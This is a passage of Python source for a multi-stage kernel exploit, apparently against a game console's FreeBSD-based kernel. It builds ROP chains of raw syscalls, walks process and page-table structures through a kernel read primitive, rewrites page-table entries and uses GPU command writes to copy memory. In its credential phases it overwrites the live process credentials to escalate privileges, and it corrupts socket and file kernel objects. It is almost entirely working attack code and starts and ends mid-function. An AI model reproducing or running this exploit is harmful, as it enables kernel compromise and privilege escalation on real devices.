        q['jxOk'] = False
        q['jitDone'] = False
        q['phase'] = 'kprep'; q['kpStep'] = 'setup1'
        return True

    def _parse_kprep_setup1(self, rep, blob):
        """R11av: parse setup1 (pipe + 2 sockets + errno; 2 spare socket pairs
        created on attempt 1).  Retry uses a pre-created spare pair because
        socket() fails after a failed payload attempt (moto-32)."""
        q = self.q
        v = struct.unpack('<10Q', rep)
        p0, p1 = struct.unpack('<2i', blob)
        is_retry = q.get('jxTry', 0) > 0
        errP = u32(rep, 0x18); errM = u32(rep, 0x20); errV = u32(rep, 0x28)
        if is_retry:
            idx = q.get('jxTry', 1) - 1
            spares = q.get('kpSpares', [])
            sm, sv = spares[idx] if 0 <= idx < len(spares) else (-1, -1)
        else:
            sm = s64(v[1]); sv = s64(v[2])
            q['kpSpares'] = [(s64(v[6]), s64(v[7])),
                             (s64(v[8]), s64(v[9]))]
        q['kpMaster'] = sm; q['kpVictim'] = sv
        q['kpPipe0'] = p0; q['kpPipe1'] = p1
        ok = (s64(v[0]) == 0 and sm >= 0 and sv >= 0 and p0 >= 0 and p1 >= 0)
        if is_retry:
            print(f'    kprep setup1 retry={q.get("jxTry")} pipeRet={s64(v[0])} '
                  f'pipe={p0},{p1} errP={errP} spare={sm},{sv} ok={ok}')
        else:
            print(f'    kprep setup1 pipeRet={s64(v[0])} sockM={sm} sockV={sv} '
                  f'pipe={p0},{p1} errP={errP} errM={errM} errV={errV} '
                  f'spares={q["kpSpares"]} ok={ok}')
        return ok

    def run_post_phases(self):
        q = self.q
        a = self.arena
        def canon(x): return 0xFFFF800000000000 <= (x & M64) <= 0xFFFFFFFFFFFFFFFF
        q.update({'phase': 'walk', 'walkStep': 'bucket', 'dynAddr': q['bucketAddr'],
                  'walkLabel': 'S', 'walkVA': q['dbgS'], 'pageOk': False,
                  'aliasOk': False, 'curProc': 0, 'procTries': 0,
                  'rootOk': True, 'jitDone': False, 'vstep': 'vmid',
                  'restoreIdx': 0, 'restoreAllOk': True, 'restoreKind': 'K',
                  'gpuMapRet': -1, 'writeRet': [9, 9, 9, 9]})
        for _ in range(240):
            phase = q['phase']
            # ── walk ────────────────────────────────────────────────
            if phase == 'walk':
                dyn = q['dynAddr']; step = q['walkStep']
                lo, hi, okret = self.read16_stage(dyn, f'walk:{step}')
                if lo is None:
                    print('    walk read failed'); return False
                if step == 'bucket':
                    q['curProc'] = lo; q['procTries'] = 0
                    if canon(lo):
                        q['walkStep'] = 'proc'; q['dynAddr'] = (lo + 0xB8) & M64
                    else:
                        q['phase'] = 'restore'
                    print(f'    walk bucket -> proc=0x{lo:x} next={q["walkStep"]}')
                elif step == 'proc':
                    pidRead = (lo >> 32) & 0xFFFFFFFF
                    nxt = hi
                    q['procTries'] += 1
                    if pidRead == (q['pid'] & 0xFFFFFFFF):
                        q['walkStep'] = 'vmspace'
                        q['dynAddr'] = (q['curProc'] + 0x200) & M64
                    elif canon(nxt) and q['procTries'] < 12:
                        q['curProc'] = nxt
                        q['dynAddr'] = (nxt + 0xB8) & M64
                    else:
                        q['phase'] = 'restore'
                    print(f'    walk proc try={q["procTries"]} proc=0x{q["curProc"]:x} '
                          f'pidRead={pidRead} next=0x{nxt:x} -> {q["walkStep"]}')
                elif step == 'vmspace':
                    q['vmspace'] = lo
                    if canon(lo):
                        q['pmap'] = (lo + 0x2E8) & M64
                        q['walkStep'] = 'pml4ptr'
                        q['dynAddr'] = (q['pmap'] + 0x20) & M64
                    else:
                        q['phase'] = 'restore'
                    print(f'    walk vmspace=0x{lo:x} pmap=0x{q["pmap"]:x}')
                elif step == 'pmap':
                    q['pmap'] = lo
                    if canon(lo):
                        q['walkStep'] = 'pml4ptr'; q['dynAddr'] = (lo + 0x20) & M64
                    else:
                        q['phase'] = 'restore'
                elif step == 'pml4ptr':
                    q['pml4'] = lo
                    S = q['walkVA']
                    q['idx'] = {'pml4': (S >> 39) & 0x1FF,
                                'pdpt': (S >> 30) & 0x1FF,
                                'pd': (S >> 21) & 0x1FF,
                                'pt': (S >> 12) & 0x1FF}
                    if canon(lo):
                        q['walkStep'] = 'pml4e'
                        q['dynAddr'] = (lo + q['idx']['pml4'] * 8) & M64
                    else:
                        q['phase'] = 'restore'
                    print(f'    walk pml4=0x{lo:x} idx={q["idx"]}')
                elif step == 'pml4e':
                    q['pml4e'] = lo; entry = lo
                    if entry & 1:
                        table = entry & 0x000FFFFFFFFFF000
                        q['walkStep'] = 'pdpte'
                        q['dynAddr'] = (q['dmapBase'] + table +
                                        q['idx']['pdpt'] * 8) & M64
                    else:
                        q['phase'] = 'restore'
                elif step == 'pdpte':
                    q['pdpte'] = lo; entry = lo
                    if not (entry & 1):
                        q['phase'] = 'restore'
                    elif entry & 0x80:
                        phys = ((entry & 0x000FFFFFC0000000) |
                                (q['walkVA'] & 0x3FFFFFFF)) & M64
                        self._record_leaf(entry, 1, dyn, phys)
                    else:
                        table = entry & 0x000FFFFFFFFFF000
                        q['walkStep'] = 'pde'
                        q['dynAddr'] = (q['dmapBase'] + table +
                                        q['idx']['pd'] * 8) & M64
                elif step == 'pde':
                    q['pde'] = lo; entry = lo
                    if not (entry & 1):
                        q['phase'] = 'restore'
                    elif entry & 0x80:
                        phys = ((entry & 0x000FFFFFFFE00000) |
                                (q['walkVA'] & 0x1FFFFF)) & M64
                        self._record_leaf(entry, 2, dyn, phys)
                    else:
                        table = entry & 0x000FFFFFFFFFF000
                        q['walkStep'] = 'pte'
                        q['dynAddr'] = (q['dmapBase'] + table +
                                        q['idx']['pt'] * 8) & M64
                elif step == 'pte':
                    q['pte'] = lo; entry = lo
                    if entry & 1:
                        phys = ((entry & 0x000FFFFFFFFFF000) |
                                (q['walkVA'] & 0xFFF)) & M64
                        self._record_leaf(entry, 3, dyn, phys)
                    else:
                        q['phase'] = 'restore'
                elif step == 'alias_check':
                    ok = (q.get('pageOk') and lo == q['flagsPre'][0] and
                          hi == q['flagsPre'][1])
                    q['aliasOk'] = ok
                    print(f'    walk alias_check lo=0x{lo:x} hi=0x{hi:x} '
                          f'exp=0x{q["flagsPre"][0]:x},0x{q["flagsPre"][1]:x} ok={ok}')
                    if ok:
                        self._start_walk('alias', q['dmapAlias'])
                    else:
                        q['phase'] = 'restore'
                else:
                    print(f'    walk unknown step {step}')
                    q['phase'] = 'restore'
                continue
            # ── read_copypte ────────────────────────────────────────
            if phase == 'read_copypte':
                lo, hi, okret = self.read16_stage(q['copyPTEAddr'], 'copypte')
                if lo is None:
                    print('    read_copypte failed'); return False
                cp = lo
                q['copyLeafVal'] = cp
                q['copyPhys'] = cp & 0x000FFFFFFFFFF000
                q['copyOk'] = (cp != 0 and (cp & 1) != 0 and q['copyPhys'] != 0)
                if q['copyOk']:
                    flags = q['pteSVal'] & 0xFFF0000000000FFF
                    q['newPteTest'] = (flags | (q['pteSVal'] & 0x000FFFFFFFFFF000) | 4) & M64
                    q['newPteS'] = (flags | q['copyPhys']) & M64
                    q['phase'] = 'testwrite'
                else:
                    q['phase'] = 'restore'
                print(f'    read_copypte leaf=0x{cp:x} phys=0x{q["copyPhys"]:x} '
                      f'ok={q["copyOk"]} newPteTest=0x{q.get("newPteTest",0):x} '
                      f'newPteS=0x{q.get("newPteS",0):x}')
                continue
            # ── testwrite ───────────────────────────────────────────
            if phase == 'testwrite':
                self.set_slot(40, (q['testAlias'] - 0x14) & M64)
                self.set_slot(39, (q['testAlias'] - 0xBC) & M64)
                def body(r, rep, ro):
                    self.sc(r, 123, q['hitFd'] + 40, 0x11223344, 0x55667788,
                            out=rep + ro)
                    self.sc(r, 54, q['hitFd'] + 39, 0x4004A101,
                            a + F_DROUT, out=rep + ro + 8)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x30,
                                             extra_writes=[(a + F_DROUT, 4)],
                                             post_reads=[4])
                if len(rep) != 0x30 or len(blobs[0]) != 4:
                    print('    testwrite report/blob missing')
                    return False
                twr = s64(u64(rep, 0x20)); val = u32(blobs[0], 0)
                q['testRead'] = val
                ok = (val == 0x11223344)
                print(f'    testwrite fchown=0x{twr:x} read=0x{val:x} ok={ok}')
                q['phase'] = 'remap_read' if ok else 'restore'
                continue
            # ── remap_read ──────────────────────────────────────────
            if phase == 'remap_read':
                self.set_slot(40, (q['copyPTEAddr'] - 0x14) & M64)
                np = q['newPteTest']
                def body(r, rep, ro):
                    self.sc(r, 123, q['hitFd'] + 40, np & 0xFFFFFFFF,
                            (np >> 32) & 0xFFFFFFFF, out=rep + ro)
                    self.sc(r, 74, P756_COPY, 0x1000, 1, out=rep + ro + 8)
                    self.sc(r, 478, q['xferFd'], 0, 0, out=rep + ro + 0x10)
                    self.sc(r, 4, q['xferFd'], P756_COPY, 0x1000, out=rep + ro + 0x18)
                    cl = q['copyLeafVal']
                    self.sc(r, 123, q['hitFd'] + 40, cl & 0xFFFFFFFF,
                            (cl >> 32) & 0xFFFFFFFF, out=rep + ro + 0x20)
                    self.sc(r, 74, P756_COPY, 0x1000, 0x33, out=rep + ro + 0x28)
                    self.sc(r, 478, q['xferFd'], 0, 0, out=rep + ro + 0x30)
                    self.sc(r, 3, q['xferFd'], a + F_SPAGE, 0x1000, out=rep + ro + 0x38)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x60,
                                             extra_writes=[(a + F_SPAGE, 0x1000)],
                                             post_reads=[0x1000], timeout=25)
                if len(rep) != 0x60 or len(blobs[0]) != 0x1000:
                    print(f'    remap_read report/blob missing '
                          f'({len(rep)}/{len(blobs[0])})')
                    return False
                sp = blobs[0]
                sf = u64(sp, 0x64); t = u64(sp, 0x6C)
                qa = u64(sp, 0x88); ut = u64(sp, 0xEC)
                ok = (sf == q['flagsPre'][0] and t == q['flagsPre'][1] and
                      qa == q['flagsPre'][2] and ut == q['flagsPre'][3])
                print(f'    remap_read sf=0x{sf:x} t=0x{t:x} qa=0x{qa:x} '
                      f'ut=0x{ut:x} ok={ok}')
                if ok:
                    self.sPage = bytearray(sp)
                    put_u64(self.sPage, 0x64, q['flagsNew'][0])
                    put_u64(self.sPage, 0x6C, q['flagsNew'][1])
                    put_u64(self.sPage, 0x88, q['flagsNew'][2])
                    put_u64(self.sPage, 0xEC, q['flagsNew'][3])
                    q['vstep'] = 'vmid'
                    q['dynAddr'] = (q['vmspace'] + 0x1E0) & M64
                    q['phase'] = 'vmid_walk'
                else:
                    q['phase'] = 'restore'
                continue
            # ── vmid_walk ───────────────────────────────────────────
            if phase == 'vmid_walk':
                dyn = q['dynAddr']; step = q['vstep']
                lo, hi, okret = self.read16_stage(dyn, f'vmid:{step}')
                if lo is None:
                    print('    vmid read failed'); return False
                isK = canon
                def goodphys(x): return 0 < x < 0x1000000000
                def h64(x): return f'0x{x & M64:016x}'
                if step == 'vmid':
                    vmid = u32(struct.pack('<Q', lo), 0)  # wrong; need drOut+0x0c
                    # We need bytes 0..16; lo=u64(0), hi=u64(8); w32 at +0x0c is high32 of hi
                    vmid_u = (hi >> 32) & 0xFFFFFFFF
                    vmid = vmid_u if vmid_u < 0x80000000 else vmid_u - 0x100000000
                    q['vmid'] = vmid
                    if 1 <= vmid <= 14:
                        q['vmidRec'] = (0xFFFFFFFF83DEA570 + q['slide'] + vmid * 0x100) & M64
                        q['vstep'] = 'rec'
                        q['dynAddr'] = (q['vmidRec'] + 0x30) & M64
                    else:
                        q['phase'] = 'remap_write'
                    print(f'    vmid_walk vmid={vmid} rec=0x{q.get("vmidRec",0):x} -> {q["vstep"]}')
                elif step == 'rec':
                    root = hi
                    if isK(root):
                        q['vmidRoot'] = root
                        idx39 = (P756_COPY >> 39) & 0x1FF
                        q['dynAddr'] = (root + idx39 * 8) & M64
                        q['vstep'] = 'root'
                    else:
                        q['phase'] = 'remap_write'
                    print(f'    vmid rec root=0x{root:x}')
                elif step == 'root':
                    q['vmRootEnt'] = lo
                    phys = lo & 0x0000FFFFFFFFFFC0
                    if (lo & 1) and goodphys(phys):
                        child = (q['dmapBase'] + phys) & M64
                        idx30 = (P756_COPY >> 30) & 0x1FF
                        q['dynAddr'] = (child + idx30 * 8) & M64
                        q['vstep'] = 'pdp'
                    else:
                        q['phase'] = 'remap_write'
                elif step == 'pdp':
                    q['vmPdpEnt'] = lo
                    phys = lo & 0x0000FFFFFFFFFFC0
                    if (lo & 1) and goodphys(phys):
                        child = (q['dmapBase'] + phys) & M64
                        idx21 = (P756_COPY >> 21) & 0x1FF
                        q['dynAddr'] = (child + idx21 * 8) & M64
                        q['vstep'] = 'pd'
                    else:
                        q['phase'] = 'remap_write'
                elif step == 'pd':
                    q['vmPdEnt'] = lo
                    phys = lo & 0x0000FFFFFFFFFFC0
                    if (lo & 1) and goodphys(phys):
                        child = (q['dmapBase'] + phys) & M64
                        idx8k = (P756_COPY >> 13) & 0xFF
                        q['dynAddr'] = (child + 0x800 + idx8k * 8) & M64
                        q['vstep'] = 'leaf'
                    else:
                        q['phase'] = 'remap_write'
                    print(f'    vmid pd ent=0x{lo:x} -> {q.get("vstep")} '
                          f'dyn=0x{q.get("dynAddr",0):x}')
                elif step == 'leaf':
                    entry = lo; pMask = 0xFFFFFFF000
                    sPhys = q['pteSVal'] & pMask
                    newLeaf = ((entry & (M64 ^ pMask)) | sPhys) & M64
                    q['vmidLeafAddr'] = q['dynAddr']
                    q['vmidLeafVal'] = entry
                    q['vmidNewLeaf'] = newLeaf
                    if (entry & 1) and sPhys != 0:
                        q['phase'] = 'vmid_patch'
                    else:
                        q['phase'] = 'remap_write'
                    print(f'    vmid leaf addr=0x{q["vmidLeafAddr"]:x} '
                          f'leaf=0x{entry:x} sPhys=0x{sPhys:x} '
                          f'new=0x{newLeaf:x} -> {q["phase"]}')
                else:
                    print(f'    vmid unknown step {step}')
                    q['phase'] = 'remap_write'
                continue
            # ── vmid_patch ──────────────────────────────────────────
            if phase == 'vmid_patch':
                self.set_slot(40, (q['vmidLeafAddr'] - 0x14) & M64)
                nl = q['vmidNewLeaf']
                def body(r, rep, ro):
                    self.sc(r, 123, q['hitFd'] + 40, nl & 0xFFFFFFFF,
                            (nl >> 32) & 0xFFFFFFFF, out=rep + ro)
                rep, _ = self.page_stage(q['pm4W24'], body, 0x28)
                if len(rep) != 0x28:
                    print('    vmid_patch report missing'); return False
                mr = s64(u64(rep, 0x20))
                q['vmidPatchRet'] = mr; q['gpuMapRet'] = mr
                print(f'    vmid_patch fchown={mr} newLeaf=0x{nl:x}')
                q['phase'] = 'gpu_copy' if mr == 0 else 'remap_write'
                continue
            # ── gpu_copy ────────────────────────────────────────────
            if phase == 'gpu_copy':
                descgw = make_pm4_write(P756_SRC, P756_COPY, 0x1000)
                def builder(stage_addr, next_addr):
                    r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                    self.recv_into(r, P756_SRC, 0x1000, out=rep + 0x00)
                    self.recv_into(r, P756_CMD, 0x1c, out=rep + 0x08)
                    self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                            a + F_SUBWRITE, out=rep + 0x10)
                    self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x18)
                    lv = q['vmidLeafVal']
                    self.sc(r, 123, q['hitFd'] + 40, lv & 0xFFFFFFFF,
                            (lv >> 32) & 0xFFFFFFFF, out=rep + 0x20)
                    for i in range(8):
                        self.sc(r, 54, q['hitFd'] + 28 + i, 0x4004A101,
                                a + F_DROUT + i * 4, out=rep + 0x28 + i * 8)
                    self.finish(r, stage_addr, next_addr, 0x28 + 8 * 8,
                                extra=[(a + F_DROUT, 32)])
                    return wrap(r.build(), stage_addr)
                payload = bytes(self.sPage[:0x1000]) + descgw
                rep = self.send_and_wait(self.cur_stage, builder, payload,
                                         0x28 + 8 * 8, timeout=15)
                blob = self.recv_n(32, 5)
                if len(rep) != 0x28 + 64 or len(blob) != 32:
                    print(f'    gpu_copy report/blob missing '
                          f'({len(rep)}/{len(blob)})')
                    return False
                post = [u64(blob, 0), u64(blob, 8), u64(blob, 16), u64(blob, 24)]
                restret = s64(u64(rep, 0x20))
                match = (post == q['flagsNew'])
                q['flagsPost'] = post; q['gpuDirectOk'] = match
                q['writeRet'] = [0, 0, 0, 0] if (q.get('gpuMapRet') == 0 and
                                                restret == 0) else [q.get('gpuMapRet'), restret, 1, 1]
                print(f'    gpu_copy rest={restret} post={[hex(x) for x in post]} '
                      f'new={[hex(x) for x in q["flagsNew"]]} match={match}')
                if match:
                    eligible = (q.get('rootOk') and canon(q.get('curProc', 0)) and
                                q.get('hitFd', -1) >= 0 and q.get('twentyTwo') and
                                not q.get('jitDone'))
                    q['phase'] = 'jit_cred' if eligible else 'verify'
                else:
                    q['phase'] = 'remap_write'
                continue
            # ── jit_cred ────────────────────────────────────────────
            if phase == 'jit_cred':
                cp = q['curProc']
                self.set_slot(36, (cp + 0x40 - 0xBC) & M64)
                self.set_slot(37, (cp + 0x44 - 0xBC) & M64)
                def body(r, rep, ro):
                    self.sc(r, 54, q['hitFd'] + 36, 0x4004A101,
                            a + F_OUT + 0x00, out=rep + ro)
                    self.sc(r, 54, q['hitFd'] + 37, 0x4004A101,
                            a + F_OUT + 0x10, out=rep + ro + 8)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x30,
                                             extra_writes=[(a + F_OUT, 0x20)],
                                             post_reads=[0x20])
                if len(rep) != 0x30 or len(blobs[0]) != 0x20:
                    print('    jit_cred missing'); return False
                rets = struct.unpack_from('<2Q', rep, 0x20)
                lo = u32(blobs[0], 0); hi = u32(blobs[0], 0x10)
                lc = lo | (hi << 32)
                ok = (all(s64(x) == 0 for x in rets) and lo != 0xFFFFFFFF and
                      hi != 0xFFFFFFFF and
                      0xFFFF800000000000 <= lc < 0xFFFFFFFFFFFFFFFF and
                      (lc & 7) == 0)
                q['liveCred'] = lc; q['liveCredLo'] = lo; q['liveCredHi'] = hi
                q['liveCredOk'] = ok
                print(f'    jit_cred liveCred=0x{lc:x} rets={list(map(hex,rets))} ok={ok}')
                q['phase'] = 'jit_read' if ok else 'verify'
                continue
            # ── jit_read ────────────────────────────────────────────
            if phase == 'jit_read':
                lc = q['liveCred']
                for idx, off in ((7, 0x68), (8, 0x6C), (9, 0x80),
                                 (17, 0x84), (18, 0x88), (19, 0x82)):
                    self.set_slot(idx, (lc + off - 0xBC) & M64)
                slots = [7, 8, 9, 17, 18, 19]
                def body(r, rep, ro):
                    for i, sl in enumerate(slots):
                        self.sc(r, 54, q['hitFd'] + sl, 0x4004A101,
                                a + F_OUT + i * 0x10, out=rep + ro + i * 8)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x20 + 6 * 8,
                                             extra_writes=[(a + F_OUT, 0x60)],
                                             post_reads=[0x60])
                if len(rep) != 0x20 + 48 or len(blobs[0]) != 0x60:
                    print('    jit_read missing'); return False
                rets = struct.unpack_from('<6Q', rep, 0x20)
                b = blobs[0]
                c1lo = u32(b, 0); c1hi = u32(b, 0x10); a80 = u32(b, 0x20)
                a84 = u32(b, 0x30); a88 = u32(b, 0x40); a82 = u32(b, 0x50)
                ok = all(s64(x) == 0 for x in rets)
                q.update({'jitC1Lo': c1lo, 'jitC1Hi': c1hi, 'jitA80': a80,
                          'jitA84': a84, 'jitA88': a88, 'jitA82raw': a82,
                          'jitReadOk': ok})
                print(f'    jit_read c1=0x{c1hi:08x}{c1lo:08x} a80=0x{a80:08x} '
                      f'a84=0x{a84:08x} a88=0x{a88:08x} a82=0x{a82:08x} ok={ok}')
                if ok:
                    q['phase'] = 'kprep'; q['kpStep'] = 'setup1'
                    q['kpMaster'] = -1; q['kpVictim'] = -1
                    q['kpPipe0'] = -1; q['kpPipe1'] = -1
                    q['kpPipeFile'] = 0; q['kpKdata'] = 0; q['kpWr'] = []
                    q['kpRd'] = [0, 0, 0, 0]
                else:
                    q['phase'] = 'verify'
                continue
            # ── kprep ───────────────────────────────────────────────
            if phase == 'kprep':
                step = q['kpStep']
                def to_verify():
                    q['jitDone'] = True; q['jxStep'] = 'done'; q['phase'] = 'verify'
                if step == 'setup1':
                    is_retry = q.get('jxTry', 0) > 0
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.sc(r, 687, a + F_SPAGE + 0x400, 4, out=rep + 0x00)
                        self.store_errno(r, rep + 0x18)
                        if not is_retry:
                            self.sc(r, 97, 28, 2, 17, out=rep + 0x08)
                            self.store_errno(r, rep + 0x20)
                            self.sc(r, 97, 28, 2, 17, out=rep + 0x10)
                            self.store_errno(r, rep + 0x28)
                            # R11av: 2 spare socket pairs for kprep retries
                            # (socket() fails after a failed payload run).
                            for si in range(4):
                                self.sc(r, 97, 28, 2, 17,
                                        out=rep + 0x30 + si * 8)
                        self.finish(r, stage_addr, next_addr, 0x50,
                                    extra=[(a + F_SPAGE + 0x400, 8)])
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 0x50,
                                             timeout=10)
                    blob = self.recv_n(8, 5)
                    if len(rep) != 0x50 or len(blob) != 8:
                        print('    kprep setup1 missing'); return False
                    if self._parse_kprep_setup1(rep, blob):
                        q['kpStep'] = 'setup2'
                    else:
                        to_verify()
                    continue
                if step == 'setup2':
                    mb = struct.pack('<III', 20, 41, 61) + b'\x00' * 12
                    zb = b'\x00' * 20
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.recv_into(r, a + F_SPAGE + 0x480, 24, out=rep + 0x00)
                        self.recv_into(r, a + F_SPAGE + 0x4C0, 20, out=rep + 0x08)
                        self.sc(r, 105, q['kpMaster'], 41, 25,
                                a4=a + F_SPAGE + 0x480, a5=24, out=rep + 0x10)
                        self.sc(r, 105, q['kpVictim'], 41, 46,
                                a4=a + F_SPAGE + 0x4C0, a5=20, out=rep + 0x18)
                        self.finish(r, stage_addr, next_addr, 0x20)
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, mb + zb,
                                             0x20, timeout=10)
                    if len(rep) != 0x20:
                        print('    kprep setup2 missing'); return False
                    v = struct.unpack('<4Q', rep)
                    ok = s64(v[2]) == 0 and s64(v[3]) == 0
                    print(f'    kprep setup2 optM={s64(v[2])} optV={s64(v[3])} ok={ok}')
                    if ok:
                        q['kpStep'] = 'r_pfd'
                        cp = q['curProc']
                        q['kpRd'] = [(cp + 0x48) & M64, (cp + 0x4C) & M64,
                                     (cp + 0x48) & M64, (cp + 0x4C) & M64]
                    else:
                        to_verify()
                    continue
                if step == 'write':
                    vals = q['kpWr']
                    for i in range(4):
                        self.set_slot(40 + i, (vals[i]['addr'] - 0x14) & M64)
                    def body(r, rep, ro):
                        for i in range(4):
                            v = vals[i]['val']
                            self.sc(r, 123, q['hitFd'] + 40 + i,
                                    v & 0xFFFFFFFF, (v >> 32) & 0xFFFFFFFF,
                                    out=rep + ro + i * 8)
                    rep, _ = self.page_stage(q['pm4W24'], body, 0x20 + 32)
                    if len(rep) != 0x40:
                        print('    kprep write missing'); return False
                    r0, r1, r2, r3 = [s64(x) for x in
                                      struct.unpack_from('<4Q', rep, 0x20)]
                    q['kpPipeFile'] = q['kpFileP']
                    q['kpKdata'] = (0xFFFFFFFF80EF0000 + q['slide']) & M64
                    isK = canon
                    ok = (r0 == 0 and r1 == 0 and r2 == 0 and r3 == 0 and
                          q['kpMaster'] >= 0 and q['kpVictim'] >= 0 and
                          q['kpPipe0'] >= 0 and q['kpPipe1'] >= 0 and
                          isK(q['kpPipeFile']) and isK(q['kpInpM']) and
                          isK(q['kpInpV']))
                    print(f'    kprep write rets={r0},{r1},{r2},{r3} '
                          f'pipeFile=0x{q["kpPipeFile"]:x} kdata=0x{q["kpKdata"]:x} ok={ok}')
                    if ok: q['kpStep'] = 'diag'
                    else: to_verify()
                    continue
                if step == 'diag':
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.sc(r, 649, 2, 8, a + F_SPAGE + 0x500, out=rep)
                        self.finish(r, stage_addr, next_addr, 8,
                                    extra=[(a + F_SPAGE + 0x500, 8)])
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 8,
                                             timeout=10)
                    blob = self.recv_n(8, 5)
                    if len(rep) != 8 or len(blob) != 8:
                        print('    kprep diag missing'); return False
                    ret = s64(struct.unpack('<Q', rep)[0])
                    ptr = u64(blob, 0)
                    print(f'    kprep diag ret={ret} ptr=0x{ptr:x}')
                    q['phase'] = 'jit_write'
                    continue
                # r_* read steps
                kpRd = q['kpRd']
                for i in range(4):
                    self.set_slot(36 + i, (kpRd[i] - 0xBC) & M64)
                def body_kp(r, rep, ro):
                    for i in range(4):
                        self.sc(r, 54, q['hitFd'] + 36 + i, 0x4004A101,
                                a + F_DROUT + i * 4, out=rep + ro + i * 8)
                rep, blobs = self.page_stage(q['pm4W24'], body_kp,
                                             0x40,
                                             extra_writes=[(a + F_DROUT, 16)],
                                             post_reads=[16])
                if len(rep) != 0x40 or len(blobs[0]) != 16:
                    print(f'    kprep {step} read missing'); return False
                blob = blobs[0]
                q0 = u64(blob, 0); q1 = u64(blob, 8)
                def h64(x): return f'0x{x & M64:016x}'
                isK = canon
                if step == 'r_pfd':
                    q['kpPFd'] = q0
                    print(f'    kprep r_pfd pfd={h64(q0)}')
                    if isK(q0):
                        q['kpStep'] = 'r_fdfiles'; self._kp_set_rd(q0, q0)
                    else: to_verify()
                elif step == 'r_fdfiles':
                    q['kpFdFiles'] = q0
                    print(f'    kprep r_fdfiles fdfiles={h64(q0)}')
                    if isK(q0):
                        q['kpStep'] = 'r_fde_mv'
                        self._kp_set_rd(q0 + 8 + q['kpMaster'] * 0x30,
                                        q0 + 8 + q['kpVictim'] * 0x30)
                    else: to_verify()
                elif step == 'r_fde_mv':
                    q['kpFdeM'] = q0; q['kpFdeV'] = q1
                    print(f'    kprep r_fde_mv M={h64(q0)} V={h64(q1)}')
                    if isK(q0) and isK(q1):
                        q['kpStep'] = 'r_file_mv'; self._kp_set_rd(q0, q1)
                    else: to_verify()
                elif step == 'r_file_mv':
                    q['kpFileM'] = q0; q['kpFileV'] = q1
                    print(f'    kprep r_file_mv M={h64(q0)} V={h64(q1)}')
                    if isK(q0) and isK(q1):
                        q['kpStep'] = 'r_pcb_mv'
                        self._kp_set_rd(q0 + 0x18, q1 + 0x18)
                    else: to_verify()
                elif step == 'r_pcb_mv':
                    q['kpPcbM'] = q0; q['kpPcbV'] = q1
                    print(f'    kprep r_pcb_mv M={h64(q0)} V={h64(q1)}')
                    if isK(q0) and isK(q1):
                        q['kpStep'] = 'r_inp_mv'
                        self._kp_set_rd(q0 + 0x120, q1 + 0x120)
                    else: to_verify()
                elif step == 'r_inp_mv':
                    q['kpInpM'] = q0; q['kpInpV'] = q1
                    print(f'    kprep r_inp_mv M={h64(q0)} V={h64(q1)}')
                    if isK(q0) and isK(q1):
                        q['kpStep'] = 'r_fdep_cntm'
                        self._kp_set_rd(q['kpFdFiles'] + 8 + q['kpPipe0'] * 0x30,
                                        q['kpFileM'])
                    else: to_verify()
                elif step == 'r_fdep_cntm':
                    q['kpFdeP'] = q0; q['kpCntM8'] = q1
                    print(f'    kprep r_fdep_cntm fdeP={h64(q0)} cntM8={h64(q1)}')
                    if isK(q0):
                        q['kpStep'] = 'r_filep_cntv'
                        self._kp_set_rd(q0, q['kpFileV'])
                    else: to_verify()
                elif step == 'r_filep_cntv':
                    q['kpFileP'] = q0; q['kpCntV8'] = q1
                    print(f'    kprep r_filep_cntv fileP={h64(q0)} cntV8={h64(q1)}')
                    if isK(q0):
                        q['kpStep'] = 'r_tclass'
                        self._kp_set_rd(q['kpInpM'] + 0xC0, q['kpInpM'] + 0xC0)
                    else: to_verify()
                elif step == 'r_tclass':
                    q['kpTcOld8'] = q0
                    cntM = ((q['kpCntM8'] & 0xFFFFFFFF) + 1) & 0xFFFFFFFF
                    cntV = ((q['kpCntV8'] & 0xFFFFFFFF) + 1) & 0xFFFFFFFF
                    q['kpWr'] = [
                        {'addr': (q['kpInpM'] + 0x10) & M64,
                         'val': (q['kpInpV'] + 0x10) & M64},
                        {'addr': (q['kpInpM'] + 0xC0) & M64,
                         'val': ((q['kpTcOld8'] & 0xFFFFFFFF00000000) | 0x13370000) & M64},
                        {'addr': q['kpFileM'],
                         'val': ((q['kpCntM8'] & 0xFFFFFFFF00000000) | cntM) & M64},
                        {'addr': q['kpFileV'],
                         'val': ((q['kpCntV8'] & 0xFFFFFFFF00000000) | cntV) & M64},
                    ]
                    q['kpStep'] = 'write'
                    print(f'    kprep r_tclass old=0x{q0:x} cntM=0x{q["kpCntM8"]:x} '
                          f'cntV=0x{q["kpCntV8"]:x}')
                else:
                    print(f'    kprep unknown step {step}')
                    to_verify()
                continue
            # ── jit_write ───────────────────────────────────────────
            if phase == 'jit_write':
                lc = q['liveCred']
                self.set_slot(20, (lc + 0x68 - 0x14) & M64)
                self.set_slot(21, (lc + 0x82 - 0x14) & M64)
                c1lo = q['jitC1Lo'] & 0xFFFFFFFF
                c1hi = ((q['jitC1Hi'] & 0xFFFFFFFF) | 0x60000000) & 0xFFFFFFFF
                a80 = q['jitA80'] & 0xFFFFFFFF
                a84 = q['jitA84'] & 0xFFFFFFFF
                a88 = q['jitA88'] & 0xFFFFFFFF
                jwA82 = (((a80 >> 16) | ((a84 & 0xFFFF) << 16) | 0x80)) & 0xFFFFFFFF
                jwA86 = (((a84 >> 16) | ((a88 & 0xFFFF) << 16))) & 0xFFFFFFFF
                def body(r, rep, ro):
                    self.sc(r, 123, q['hitFd'] + 20, c1lo, c1hi, out=rep + ro)
                    self.sc(r, 123, q['hitFd'] + 21, jwA82, jwA86, out=rep + ro + 8)
                    self.sc(r, 54, q['hitFd'] + 7, 0x4004A101,
